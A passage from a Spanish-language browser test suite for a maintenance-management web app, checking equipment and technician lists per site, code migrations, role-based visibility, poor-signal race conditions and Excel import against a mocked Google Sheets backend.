    check('M-03: las piezas del informe del cronograma y del guardado de órdenes (días del informe con su tope de 62, filas de materiales)',
      r.suma === 9 && JSON.stringify(r.fechas) === JSON.stringify(['2026-01-30', '2026-01-31', '2026-02-01', '2026-02-02']) && r.fechasTope === 62
      && JSON.stringify(r.materiales) === JSON.stringify([['OT-1', 1, 'F', 'Filtro', 2, 'und', 1500, 3000], ['OT-1', 2, '', 'Grasa', 1, 'kg', 900, 900]]) && errs.length === 0,
      { suma: r.suma, fechas: r.fechas, fechasTope: r.fechasTope, materiales: r.materiales, errs: errs.slice(0, 2) });
    await ctx.close();
  }
  {
    // Perú: CD3 en decorado y las bombas BVS1–3 (Sullair) y BVP1–2 (antes V1 y
    // V2, Pneumofore). "Agregar equipos a la operación" (Histórico por Equipo)
    // pone un equipo comprado en todas las listas de la sede y queda en la hoja.
    // El historial de V1 y V2 pasa a BVP1 y BVP2 una sola vez.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const ids = await p.evaluate(() => ({ ord: OPERACIONES.peru.spreadsheetId, inv: _invSpreadsheetId('peru'), zip: OPERACIONES.zipaquira.spreadsheetId }));
    fake.crear(ids.ord, 'Ordenes', [['NumeroOrden', 'Title', 'Equipo'], ['OT-1', 'a', 'V1'], ['OT-2', 'b', 'V2'], ['OT-3', 'c', 'CB1'], ['OT-4', 'd', 'V10']]);
    fake.crear(ids.ord, 'HorasEquipos', [['Equipo', 'HorasActuales', 'UltimaActualizacion', 'HoraBaseInformes'], ['V1', '1200', '', '']]);
    fake.crear(ids.ord, 'HVDEquipos', [['Equipo', 'Descripcion'], ['V2', 'Bomba Pneumofore']]);
    fake.crear(ids.inv, 'Movimientos', [['Código', 'Fecha', 'Tipo', 'Cantidad', 'Usuario', 'Timestamp', 'Responsable', 'Equipo Destino'], ['F1', '2026-03-01', 'SALIDA', '1', 'u', 't', 'Pedro', 'V1']]);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      window.confirmarAccion = async () => true; window.alert = () => {};
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionAutenticada = true;
      currentUser = { name: 'Ana Admin', email: 'a@x', initials: 'AA' };
      operacionActual = 'peru'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.peru.spreadsheetId;
      document.getElementById('loginOverlay')?.remove();
      const out = {};
      const cods = g => EQUIPOS_PERU[g].map(e => e[0]);
      out.decorado = cods('Compresores de Decorado'); out.modelos = EQUIPOS_PERU['Compresores de Decorado'].map(e => e[1]).join(' | ');
      out.bombas = cods('Bombas de Vacío');
      const prog = _pmProgramaVigente(new Date('2026-06-01T12:00:00'), 'peru');
      out.programa = { viejos: prog.actividades.filter(a => /^V\d$/.test(a.equipo)).length, bvp1: prog.actividades.filter(a => a.equipo === 'BVP1').length, bvp2: prog.actividades.filter(a => a.equipo === 'BVP2').length };
      // El historial de V1 y V2 pasa al código nuevo (una sola vez).
      allOrdenes = [{ id: 1, NumeroOrden: 'OT-1', Equipo: 'V1' }, { id: 4, NumeroOrden: 'OT-4', Equipo: 'V10' }];
      await _aplicarCambiosDeCodigo();
      out.memoria = allOrdenes.map(o => o.Equipo);
      await _aplicarCambiosDeCodigo();
      // Agregar un equipo desde Histórico por Equipo (la opción es solo para
      // admin: aparece al aplicar el rol, como al entrar).
      _aplicarRolUI();
      showPanel('historico'); await espera(200);
      const sel = document.getElementById('histSelectorVista'); sel.value = 'agregar'; histCambiarVista();
      out.opcionAgregar = [...sel.options].map(o => o.textContent).slice(-2);
      // Con "Otro tipo de equipo" se elige el grupo (en Antioquia, la empresa).
      const llenar = (grupo, codigo, modelo, nuevo) => {
        const tipo = document.getElementById('eqAgrTipo'); tipo.value = 'otro'; tipo.dispatchEvent(new Event('change'));
        const g = document.getElementById('eqAgrGrupo'); g.value = grupo; g.dispatchEvent(new Event('change'));
        if (nuevo) document.getElementById('eqAgrGrupoNuevo').value = nuevo;
        document.getElementById('eqAgrCodigo').value = codigo;
        if (document.getElementById('eqAgrModelo')) document.getElementById('eqAgrModelo').value = modelo || '';
      };
      llenar('Compresores de Decorado', 'cd3', ''); await agregarEquipoOperacion();
      out.repetidoFijo = document.getElementById('eqAgrMsg').textContent;
      llenar('Compresores de Decorado', ' cd4 ', 'Kaeser SM15'); await agregarEquipoOperacion(); await espera(100);
      llenar('Compresores de Decorado', 'CD4', ''); await agregarEquipoOperacion();
      out.repetidoAgregado = document.getElementById('eqAgrMsg').textContent;
      llenar('__nuevo', 'te1', 'Evapco', 'Torres de Enfriamiento'); await agregarEquipoOperacion(); await espera(100);
      out.tabla = [...document.querySelectorAll('#eqAgrContenido section:first-of-type tbody tr')].map(tr => [...tr.children].slice(0, 3).map(td => td.textContent.trim()).join('|'));
      // En todas las listas de la sede.
      const tiene = (lista, cod) => lista.some(x => x === cod || (Array.isArray(x) && x[0] === cod));
      showPanel('nueva'); await espera(100);
      out.ordenNueva = [...document.getElementById('f_equipo').options].map(o => o.textContent).filter(t => /CD4|TE1/.test(t));
      out.inventario = tiene(Object.values(_gruposEquiposParaOrden('peru')).flat(), 'CD4');
      out.hvd = _listaEquiposPlanaSede().filter(e => /CD4|TE1/.test(e));
      out.plan = _pmGruposEquipos('peru').find(g => g.nombre === 'Compresores de Decorado').equipos;
      out.planNuevo = (_pmGruposEquipos('peru').find(g => g.nombre === 'Torres de Enfriamiento') || {}).equipos;
      out.reporte = _opcionesEquiposReporte('decorado').includes('CD4');
      // Al volver a leer la hoja no queda doble.
      await cargarEquiposAgregados(); await cargarEquiposAgregados();
      out.unaVez = EQUIPOS_PERU['Compresores de Decorado'].filter(e => e[0] === 'CD4').length;
      // Quitar y volver a agregar (la misma fila).
      await quitarEquipoAgregado('CD4');
      out.quitado = tiene(EQUIPOS_PERU['Compresores de Decorado'], 'CD4');
      showPanel('historico'); sel.value = 'agregar'; histCambiarVista();
      llenar('Compresores de Decorado', 'CD4', 'Kaeser SM15'); await agregarEquipoOperacion();
      out.devuelta = tiene(EQUIPOS_PERU['Compresores de Decorado'], 'CD4');
      // Un operario no la ve: ni la opción en el selector ni el contenido.
      usuarioRol = 'operario'; _aplicarRolUI(); renderEquiposAgregados();
      out.operario = { form: !!document.getElementById('eqAgrCodigo'), filas: document.querySelectorAll('#eqAgrContenido tbody tr').length,
        opcion: [...sel.options].some(o => o.value === 'agregar'), vista: sel.value, texto: document.getElementById('eqAgrContenido').textContent.trim() };
      usuarioRol = 'admin'; _aplicarRolUI();
      out.admin = [...sel.options].some(o => o.value === 'agregar');
      // Zipaquirá: lista de nombres.
      // (Cambiar de sede recarga la página; aquí se limpia lo que la recarga limpiaría.)
      Object.keys(_cacheEncabezadosHoja).forEach(k => delete _cacheEncabezadosHoja[k]); _hojasExistentesCache = null;
      operacionActual = 'zipaquira'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      renderEquiposAgregados();
      llenar('Bombas y Enfriamiento', 'bomba agua 3', ''); await agregarEquipoOperacion();
      out.zipaquira = EQUIPOS_ZIPAQUIRA['Bombas y Enfriamiento'].slice(-1)[0];
      out.peruIntacto = tiene(EQUIPOS_PERU['Compresores de Decorado'], 'CD4') && !Object.values(EQUIPOS_PERU).flat().some(e => e[0] === 'BOMBA AGUA 3');
      // Antioquia: el equipo va dentro de su empresa y sigue ahí cuando se vuelve a cargar la lista de empresas.
      Object.keys(_cacheEncabezadosHoja).forEach(k => delete _cacheEncabezadosHoja[k]); _hojasExistentesCache = null;
      operacionActual = 'antioquia'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.antioquia.spreadsheetId;
      _aplicarEquiposEmpresas('antioquia', [{ Empresa: 'Planta Uno', Equipo: 'Bomba' }, { Empresa: 'Planta Dos', Equipo: 'Compresor Kaeser' }]);
      renderEquiposAgregados();
      llenar('Planta Uno', 'Compresor Kaeser', ''); await agregarEquipoOperacion();
      out.antioquiaGrupoVisible = document.getElementById('eqAgrGrupoCampo').style.display !== 'none';
      _aplicarEquiposEmpresas('antioquia', [{ Empresa: 'Planta Uno', Equipo: 'Bomba' }, { Empresa: 'Planta Dos', Equipo: 'Compresor Kaeser' }]);
      out.antioquia = EQUIPOS_POR_SEDE.antioquia['Planta Uno'];
      return out;
    });
    const hoja = (id, n) => fake.hoja(id, n);
    const agregados = hoja(ids.ord, 'EquiposAgregados');
    check('Perú: decorado con CD1 y CD2 (FS Curtis) y CD3 (Ingersoll Rand); bombas BVS1, BVS2, BVS3, BVP1 y BVP2; el Programa 2026 de V1 y V2 queda en BVP1 y BVP2',
      JSON.stringify(r.decorado) === JSON.stringify(['CD1', 'CD2', 'CD3']) && r.modelos === 'FS Curtis NxV55A, 55 kW | FS Curtis V55A | Ingersoll Rand R751-A125'
      && JSON.stringify(r.bombas) === JSON.stringify(['BVS1', 'BVS2', 'BVS3', 'BVP1', 'BVP2'])
      && r.programa.viejos === 0 && r.programa.bvp1 === 5 && r.programa.bvp2 === 5,
      { decorado: r.decorado, modelos: r.modelos, bombas: r.bombas, programa: r.programa });
    const ord = hoja(ids.ord, 'Ordenes').map(f => f[2]), cambios = hoja(ids.ord, 'CambiosDeCodigo');
    check('Perú: el historial de V1 y V2 (órdenes, horas, Hoja de Vida, salidas de inventario) pasa a BVP1 y BVP2 una sola vez, con constancia; V10 no se toca',
      JSON.stringify(ord) === JSON.stringify(['Equipo', 'BVP1', 'BVP2', 'CB1', 'V10']) && hoja(ids.ord, 'HorasEquipos')[1][0] === 'BVP1'
      && hoja(ids.ord, 'HVDEquipos')[1][0] === 'BVP2' && hoja(ids.inv, 'Movimientos')[1][7] === 'BVP1'
      && cambios.length === 3 && cambios[1].slice(0, 3).join() === 'V1,BVP1,3' && cambios[2].slice(0, 3).join() === 'V2,BVP2,2'
      && JSON.stringify(r.memoria) === JSON.stringify(['BVP1', 'V10']),
      { ord, cambios, memoria: r.memoria });
    check('Equipos y técnicos de la operación: está en Histórico por Equipo debajo de la Hoja de Vida; no deja repetir uno de la lista ni uno agregado; queda en la hoja con quién y cuándo, y con "Otro tipo" se puede crear un grupo nuevo',
      r.opcionAgregar[1] === 'Equipos y técnicos de la operación' && /CD3 ya está/.test(r.repetidoFijo) && /CD4 ya está/.test(r.repetidoAgregado)
      && agregados.length === 3 && agregados[1].slice(0, 3).join('|') === 'Compresores de Decorado|CD4|Kaeser SM15' && agregados[1][3] === 'Ana Admin' && agregados[1][5] === 'Activo'
      && agregados[2].slice(0, 3).join('|') === 'Torres de Enfriamiento|TE1|Evapco' && agregados[0][6] === 'Tipo' && agregados[1][6] === 'otro'
      && JSON.stringify(r.tabla) === JSON.stringify(['Compresores de Decorado|CD4|Kaeser SM15', 'Torres de Enfriamiento|TE1|Evapco']),
      { opcion: r.opcionAgregar, repetidoFijo: r.repetidoFijo, repetidoAgregado: r.repetidoAgregado, agregados, tabla: r.tabla });
    check('Equipos y técnicos de la operación: el equipo sale en la orden nueva, el inventario, la Hoja de Vida, el Plan de Mantenimiento y el reporte de su grupo, una sola vez aunque se vuelva a leer la hoja',
      r.ordenNueva.join() === 'CD4 — Kaeser SM15,TE1 — Evapco' && r.inventario && r.hvd.join() === 'CD4,TE1'
      && r.plan.includes('CD4') && JSON.stringify(r.planNuevo) === JSON.stringify(['TE1']) && r.reporte && r.unaVez === 1,
      { ordenNueva: r.ordenNueva, inventario: r.inventario, hvd: r.hvd, plan: r.plan, planNuevo: r.planNuevo, reporte: r.reporte, unaVez: r.unaVez });
    const zip = hoja(ids.zip, 'EquiposAgregados');
    check('Equipos y técnicos de la operación: quitar lo saca de las listas y volver a agregarlo usa la misma fila; un operario no la ve; en Zipaquirá entra como nombre y no toca a Perú; en Antioquia va en su empresa (aunque otra empresa tenga uno igual) y sigue al recargar las empresas',
      !r.quitado && r.devuelta && agregados.filter(f => f[1] === 'CD4').length === 1 && agregados.find(f => f[1] === 'CD4')[5] === 'Activo'
      && !r.operario.form && r.operario.filas === 0 && !r.operario.opcion && r.operario.vista === 'equipos' && /Solo un administrador/.test(r.operario.texto) && r.admin
      && r.antioquiaGrupoVisible && r.zipaquira === 'BOMBA AGUA 3' && zip.length === 2 && r.peruIntacto
      && JSON.stringify(r.antioquia) === JSON.stringify(['Planta Uno · Bomba', 'Planta Uno · Compresor Kaeser']) && errs.length === 0,
      { antioquia: r.antioquia, quitado: r.quitado, devuelta: r.devuelta, operario: r.operario, zipaquira: r.zipaquira, zip, errs: errs.slice(0, 3) });
    await ctx.close();
  }
  {
    // Equipos y técnicos con mala señal: lo que un admin agrega se cruza con
    // la lista que todavía viene de la hoja (que salió antes y no lo trae).
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.zipaquira2.spreadsheetId);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms)), $ = x => document.getElementById(x);
      window.confirmarAccion = async () => true;
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Admin', email: 'ana@x', initials: 'AA' };
      operacionActual = 'zipaquira2'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      $('loginOverlay')?.remove(); _aplicarRolUI();
      // Las lecturas y los guardados terminan cuando la prueba lo dice.
      const leer = _leerHojaSiExiste, agregarFila = appendHoja, pausas = {}, lecturas = {};
      const pausar = n => { let seguir; pausas[n] = new Promise(x => { seguir = x; }); return () => { delete pausas[n]; seguir(); }; };
      window._leerHojaSiExiste = async n => { lecturas[n] = (lecturas[n] || 0) + 1; const f = await leer(n); await pausas['leer ' + n]; return f; };
      window.appendHoja = async (n, f) => { await pausas['guardar ' + n]; return agregarFila(n, f); };
      showPanel('historico'); $('histSelectorVista').value = 'agregar'; histCambiarVista();
      await cargarEquiposAgregados(); await cargarTecnicosOperacion(); await espera(300);
      // Otro equipo agregó uno: solo está en la hoja.
      const filaEq = c => EQUIPOS_AGREGADOS_COLS.map(k => ({ Grupo: 'Alta Presión', Codigo: c, AgregadoPor: 'Otro Admin', Fecha: '2026-12-01', Estado: 'Activo', Tipo: 'alta' })[k] ?? '');
      await agregarFila(SH.equiposAgregados, [filaEq('JOY 20')]);
      const equipos = () => (_equiposAgregadosFilas.zipaquira2 || []).map(f => f.Codigo).join();
      const agregar = c => { $('eqAgrTipo').value = 'alta'; _eqAgrTipoCambio(); $('eqAgrCodigo').value = c; return agregarEquipoOperacion(); };
      const out = {};
      // 1. La lista vieja llega después de guardar.
      let llegar = pausar('leer ' + SH.equiposAgregados), carga = cargarEquiposAgregados(); await espera(150);
      await agregar('JOY 30'); out.alGuardar = equipos();
      llegar(); await carga; out.trasLaLista = equipos();
      await agregar('JOY 30'); out.repetido = $('eqAgrMsg').textContent;
      // 2. La lista llega a mitad del guardado: nada se repinta y el botón sigue en espera.
      const guardarYa = pausar('guardar ' + SH.equiposAgregados), llegarTec = pausar('leer ' + SH.tecnicosOperacion);
      carga = Promise.all([cargarEquiposAgregados(), cargarTecnicosOperacion()]); await espera(150);
      const boton = $('eqAgrBoton'), guardado = agregar('JOY 40'); llegarTec(); await espera(200);
      out.enEspera = boton.isConnected && boton.disabled && $('eqAgrMsg').textContent === 'Guardando…';
      guardarYa(); await guardado; await carga; out.trasGuardar = equipos();
      // 3. Lo mismo con un técnico.
      llegar = pausar('leer ' + SH.tecnicosOperacion); carga = cargarTecnicosOperacion(); await espera(150);
      $('tecOpNombre').value = 'luis ramírez'; await agregarTecnicoOperacion(); await quitarTecnicoOperacion('Arlins Vela');
      llegar(); await carga;
      const t = tecnicosDeOperacion('zipaquira2'); out.tecnicos = t.includes('Luis Ramírez') && !t.includes('Arlins Vela');
      // 4. Llega un equipo nuevo mientras se escribe otro: entra a la lista y no se borra lo escrito.
      await agregarFila(SH.equiposAgregados, [filaEq('JOY 50')]);
      $('eqAgrTipo').value = 'baja'; _eqAgrTipoCambio(); $('eqAgrCodigo').value = 'JOY 6'; $('eqAgrCodigo').focus(); $('tecOpNombre').value = 'Mar';
      await cargarEquiposAgregados();
      out.escrito = [equipos(), $('eqAgrTipo').value, $('eqAgrCodigo').value, $('tecOpNombre').value, $('eqAgrDestino').textContent, document.activeElement.id].join('|');
      // 5. Si la lista no cambió, no se repinta (el teclado del celular no se cierra).
      const campo = $('eqAgrCodigo'); await cargarEquiposAgregados(); await cargarTecnicosOperacion(); out.mismoCampo = campo.isConnected;
      // 6. Un guardado que falla no deja la lista esperando.
      window.appendHoja = async () => { throw new Error('sin señal'); };
      await agregar('JOY 70'); out.fallo = $('eqAgrMsg').textContent;
      const antes = lecturas[SH.equiposAgregados]; await Promise.race([cargarEquiposAgregados(), espera(3000)]);
      out.sigueLeyendo = lecturas[SH.equiposAgregados] === antes + 1; out.final = equipos();
      return out;
    });
    const enHoja = (fake.hoja(id, 'EquiposAgregados') || []).slice(1).map(f => f[1]).join();
    check('Equipos y técnicos con mala señal: lo recién agregado o quitado no lo tapa una lista que venía en camino, no queda repetido en la hoja, y entra también lo que agregó otro',
      r.alGuardar === 'JOY 30' && r.trasLaLista === 'JOY 20,JOY 30' && /^JOY 30 ya está en la lista/.test(r.repetido)
      && r.trasGuardar === 'JOY 20,JOY 30,JOY 40' && r.tecnicos && enHoja === 'JOY 20,JOY 30,JOY 40,JOY 50', { r, enHoja });
    check('Equipos y técnicos con mala señal: si la lista llega mientras se guarda, el botón sigue en espera; si llega mientras se escribe, no borra nada; un guardado que falla no la bloquea',
      r.enEspera && r.escrito === 'JOY 20,JOY 30,JOY 40,JOY 50|baja|JOY 6|Mar|Va al grupo «Baja Presión».|eqAgrCodigo' && r.mismoCampo
      && /No se pudo agregar: sin señal/.test(r.fallo) && r.sigueLeyendo && r.final === 'JOY 20,JOY 30,JOY 40,JOY 50' && errs.length === 0, { r, errs: errs.slice(0, 2) });
    await ctx.close();
  }
  {
    // Equipos y técnicos de la operación: el tipo de equipo decide su grupo
    // (y con él el reporte de compresores, sus mediciones y la Entrega de
    // Turno); los técnicos que agrega o quita un admin son la lista de los
    // reportes técnicos, de la Entrega de Turno y de las sugerencias de
    // "Responsable ejecución", cada sede con la suya.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const ids = await p.evaluate(() => ({ z2: OPERACIONES.zipaquira2.spreadsheetId, z1: OPERACIONES.zipaquira.spreadsheetId }));
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      window.confirmarAccion = async () => true;
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Admin', email: 'ana@x', initials: 'AA' };
      operacionActual = 'zipaquira2'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      document.getElementById('loginOverlay')?.remove();
      _aplicarRolUI();
      showPanel('historico'); await espera(200);
      const sel = document.getElementById('histSelectorVista'); sel.value = 'agregar'; histCambiarVista();
      const opciones = id => [...document.getElementById(id).options].map(o => o.value).filter(Boolean).join(',');
      const seccionTec = () => document.querySelectorAll('#eqAgrContenido section')[1];
      const out = {};
      out.secciones = [...document.querySelectorAll('#eqAgrContenido h3')].map(h => h.textContent.trim()).join('|');
      out.tipos = [...document.getElementById('eqAgrTipo').options].map(o => o.textContent).join('|');
      const agregar = async (tipo, codigo) => {
        const t = document.getElementById('eqAgrTipo'); t.value = tipo; t.dispatchEvent(new Event('change'));
        const res = { destino: document.getElementById('eqAgrDestino').textContent, grupoVisible: document.getElementById('eqAgrGrupoCampo').style.display !== 'none' };
        document.getElementById('eqAgrCodigo').value = codigo;
        await agregarEquipoOperacion(); await espera(50);
        return res;
      };
      document.getElementById('eqAgrCodigo').value = 'JOY 30'; await agregarEquipoOperacion();
      out.sinTipo = document.getElementById('eqAgrMsg').textContent;
      out.alta = await agregar('alta', 'joy 30');
      out.baja = await agregar('baja', 'JOY 31');
      out.secador = await agregar('secadorBaja', 'SECADOR KAESER 9');
      out.vacio = await agregar('vacio', 'BOMBA DE VACIO IR 99');
      out.otro = (await agregar('otro', 'X')).grupoVisible;
      out.grupos = [EQUIPOS_ZIPAQUIRA2['Alta Presión'].includes('JOY 30'), EQUIPOS_ZIPAQUIRA2['Baja Presión'].includes('JOY 31'),
        EQUIPOS_ZIPAQUIRA2['Baja Presión Secadores'].includes('SECADOR KAESER 9'), EQUIPOS_ZIPAQUIRA2['Bombas de Vacío'].includes('BOMBA DE VACIO IR 99')].join();
      out.reporte = _gruposCompresoresReporte('zipaquira2').map(g => g.grupo + ':' + g.equipos.filter(e => /JOY 3[01]/.test(e)).join()).join(' | ');
      out.mediciones = esCompresorBaja('JOY 31') && !esCompresorBaja('JOY 30');
      const cols = _columnasEntregaSala('zipaquira2');
      out.entrega = ['JOY 30 · Estado', 'JOY 31 · Subestación', 'SECADOR KAESER 9', 'BOMBA DE VACIO IR 99'].filter(c => cols.includes(c)).length;
      out.tablaEquipos = [...document.querySelectorAll('#eqAgrContenido section')[0].querySelectorAll('tbody tr')].map(tr => tr.cells[1].textContent.trim() + '/' + tr.cells[2].textContent.trim()).join(' | ');
      // Técnicos
      const agregarTec = async n => { document.getElementById('tecOpNombre').value = n; await agregarTecnicoOperacion(); await espera(50); return document.getElementById('tecOpMsg')?.textContent || ''; };
      out.tecAntes = [...seccionTec().querySelectorAll('tbody tr')].map(tr => tr.cells[0].textContent.trim() + '/' + tr.cells[1].textContent.trim()).join(',');
      out.repetido = await agregarTec('carlos pena');
      await agregarTec('  luis   ramírez ');
      await quitarTecnicoOperacion('Arlins Vela');
      out.tecDespues = [...seccionTec().querySelectorAll('tbody tr')].map(tr => tr.cells[0].textContent.trim() + '/' + tr.cells[1].textContent.trim()).join(',');
      out.quitados = /Quitados: Arlins Vela/.test(seccionTec().textContent);
      _llenarTecnicosReporteCompresores(); _esLlenarPersonas(); _llenarListaResponsables();
      out.enReporte = opciones('rc_tecnico'); out.enEntrega = opciones('es_entregadoPor');
      out.responsables = [...document.querySelectorAll('#listaTecnicosOperacion option')].map(o => o.value).join(',');
      out.datalist = document.getElementById('f_responsable').getAttribute('list') + ',' + document.getElementById('e_responsable').getAttribute('list');
      await agregarTec('Arlins Vela'); // vuelve, en la misma fila
      await cargarTecnicosOperacion(); await cargarTecnicosOperacion();
      out.alVolverALeer = tecnicosDeOperacion('zipaquira2').join(',');
      // Zipaquirá: los técnicos de sus formularios más los agregados, sin los quitados; no toca a Zipaquirá 2
      Object.keys(_cacheEncabezadosHoja).forEach(k => delete _cacheEncabezadosHoja[k]); _hojasExistentesCache = null;
      operacionActual = 'zipaquira'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      renderEquiposAgregados();
      await agregarTec('Pedro Gómez'); await quitarTecnicoOperacion('Yesid Ulloa');
      _llenarTecnicosReporteCompresores();
      const z1 = document.getElementById('rc_tecnico');
      out.zipa1 = { primero: z1.options[1].value, pedro: opciones('rc_tecnico').includes('Pedro Gómez'), yesid: opciones('rc_tecnico').includes('Yesid Ulloa'),
        zipa2ConYesid: tecnicosDeOperacion('zipaquira2').includes('Yesid Ulloa') };
      // Zipaquirá: un compresor de Baja y un secador agregados salen en sus reportes (con las mediciones de Baja)
      await agregar('baja', 'CB5'); await agregar('secadorAlta', 'SCA4');
      out.zipa1Equipos = { grupo: EQUIPOS_ZIPAQUIRA['Compresores de Aire'].includes('CB5') && EQUIPOS_ZIPAQUIRA['Secadores'].includes('SCA4'),
        reporte: _gruposCompresoresReporte('zipaquira')[0].equipos.slice(-1)[0], baja: esCompresorBaja('CB5'),
        secadores: _secadoresReporteZipaquira().slice(-1)[0], opcionSecador: _opcionesEquiposReporte('secadores').includes('SCA4') };
      return out;
    });
    const tec2 = fake.hoja(ids.z2, 'TecnicosOperacion'), eq2 = fake.hoja(ids.z2, 'EquiposAgregados'), tec1 = fake.hoja(ids.z1, 'TecnicosOperacion');
    check('Equipos y técnicos de la operación: dos apartados; el tipo de equipo (Alta, Baja, secadores, bombas de vacío u otro) lo pone en su grupo y dice cuál',
      r.secciones === 'Equipos|Técnicos'
      && r.tipos === 'Seleccionar…|Compresor de Alta Presión|Compresor de Baja Presión|Secador de Alta Presión|Secador de Baja Presión|Bomba de vacío|Otro tipo de equipo'
      && /Elige el tipo de equipo/.test(r.sinTipo) && /Va al grupo «Alta Presión»/.test(r.alta.destino) && !r.alta.grupoVisible && /«Bombas de Vacío»/.test(r.vacio.destino)
      && r.otro && r.grupos === 'true,true,true,true'
      && r.tablaEquipos === 'JOY 30/Compresor de Alta Presión | JOY 31/Compresor de Baja Presión | SECADOR KAESER 9/Secador de Baja Presión | BOMBA DE VACIO IR 99/Bomba de vacío'
      && eq2.length === 5 && eq2[1][0] === 'Alta Presión' && eq2[1][6] === 'alta', { r, eq2 });
    check('Equipos y técnicos de la operación: en Zipaquirá 2 el compresor agregado sale en su grupo del reporte (con las mediciones de su tipo) y todos en la Entrega de Turno',
      r.reporte === 'Baja Presión:JOY 31 | Alta Presión:JOY 30' && r.mediciones && r.entrega === 4, { reporte: r.reporte, mediciones: r.mediciones, entrega: r.entrega });
    check('Equipos y técnicos de la operación: técnicos que agrega (con mayúsculas, sin repetir "Carlos Pena") o quita un admin, con quién y cuándo; vuelven en la misma fila',
      r.tecAntes === 'Arlins Vela/Desde el inicio,Carlos Peña/Desde el inicio,Cristian Rozo/Desde el inicio,Jefry Gomez/Desde el inicio,Yesid Ulloa/Desde el inicio'
      && /Carlos Peña ya está/.test(r.repetido) && /^Carlos Peña\/Desde el inicio,Cristian Rozo\/Desde el inicio,Jefry Gomez\/Desde el inicio,Luis Ramírez\/Ana Admin · \d/.test(r.tecDespues) && r.quitados
      && tec2.length === 3 && tec2[1].slice(0, 3).join() === 'Luis Ramírez,Activo,Ana Admin' && tec2[2].slice(0, 2).join() === 'Arlins Vela,Activo'
      && r.alVolverALeer === 'Arlins Vela,Carlos Peña,Cristian Rozo,Jefry Gomez,Luis Ramírez,Yesid Ulloa', { r, tec2 });
    check('Equipos y técnicos de la operación: la lista de técnicos es la del reporte, la de la Entrega de Turno y la de las sugerencias de "Responsable ejecución"',
      r.enReporte === 'Carlos Peña,Cristian Rozo,Jefry Gomez,Luis Ramírez,Yesid Ulloa,Otras' && r.enEntrega === 'Carlos Peña,Cristian Rozo,Jefry Gomez,Luis Ramírez,Yesid Ulloa,Otras'
      && r.responsables === 'Carlos Peña,Cristian Rozo,Jefry Gomez,Luis Ramírez,Yesid Ulloa' && r.datalist === 'listaTecnicosOperacion,listaTecnicosOperacion',
      { enReporte: r.enReporte, enEntrega: r.enEntrega, responsables: r.responsables, datalist: r.datalist });
    check('Equipos y técnicos de la operación: en Zipaquirá, sus formularios con el técnico agregado y sin el quitado (Zipaquirá 2 no cambia); el compresor de Baja y el secador agregados salen en sus reportes',
      r.zipa1.primero === 'Daniel Alejandro Rodriguez Laverde' && r.zipa1.pedro && !r.zipa1.yesid && r.zipa1.zipa2ConYesid && tec1.length === 3
      && r.zipa1Equipos.grupo && r.zipa1Equipos.reporte === 'CB5' && r.zipa1Equipos.baja && r.zipa1Equipos.secadores === 'SCA4' && r.zipa1Equipos.opcionSecador
      && errs.length === 0, { zipa1: r.zipa1, equipos: r.zipa1Equipos, tec1, errs: errs.slice(0, 3) });
    await ctx.close();
  }
  {
    // Antioquia: las empresas y sus equipos se cargan desde el Excel del
    // inventario por planta a la pestaña EquiposEmpresas de la sede (no al
    // código público). La orden nueva pide la empresa y luego su equipo; el
    // editor, la Hoja de Vida y el Dashboard usan la misma lista.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const encabezado = ['#', 'Categoría', 'Tipo', 'Descripción del Equipo', 'Marca', 'Modelo', 'Serial / Placa', 'HP', 'Cambio de Equipo', 'Observaciones'];
    const excel = xlsxDePrueba([
      ['Inventario de equipos por planta'],
      ['Plantas: 2', '', 'Equipos: 5', '', 'Total: 2.400.000'],
      null,
      ['   Planta Uno - Norte'],
      ['Tarifa mensual:', '', 1500000, '', 'COP'],
      encabezado,
      [1, 'Compresor', 'Tornillo', 'Compresor KAESER SK25', 'KAESER', 'SK25', 'S-100', 25],
      [2, 'Secador', 'Refrigerado', 'Secador KAESER KRD30', 'KAESER', 'KRD30', 'S-200'],
      [3, 'Compresor', 'Tornillo', 'Compresor KAESER SK25', 'KAESER', 'SK25', 'S-101', 25],
      [3, 'Compresor', 'Tornillo', 'Compresor KAESER SK25', 'KAESER', 'SK25', 'S-101', 25],
      [4, 'Tanque', 'Pulmón'],
      null,
      ['Planta Dos'],
      ['Tarifa mensual:', 900000],
      encabezado,
      [1, 'Compresor', 'Pistón', 'Compresor ATLAS GA11', 'ATLAS', 'GA11', '', 15, '', 'Pendiente revisión'],
    ]);
    const prep = await p.evaluate(() => {
      window.alert = () => {};
      window.confirmarAccion = async () => true;
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionAutenticada = true;
      currentUser = { name: 'Ana Admin', email: 'a@x', initials: 'AA' };
      operacionActual = 'antioquia'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.antioquia.spreadsheetId;
      document.getElementById('loginOverlay')?.remove();
      sidebarGrupoExpandido.herramientas = true; renderSidebarOperaciones();
      const enMenu = [...document.querySelectorAll('[data-onclick="abrirEquiposEmpresas()"]')].length;
      abrirEquiposEmpresas();
      return { libro: GOOGLE_CONFIG.spreadsheetId, enMenu, vacia: document.getElementById('eqEmpActual').textContent.trim() };
    });
    // Una lista anterior más larga que la nueva: lo que sobra se borra.
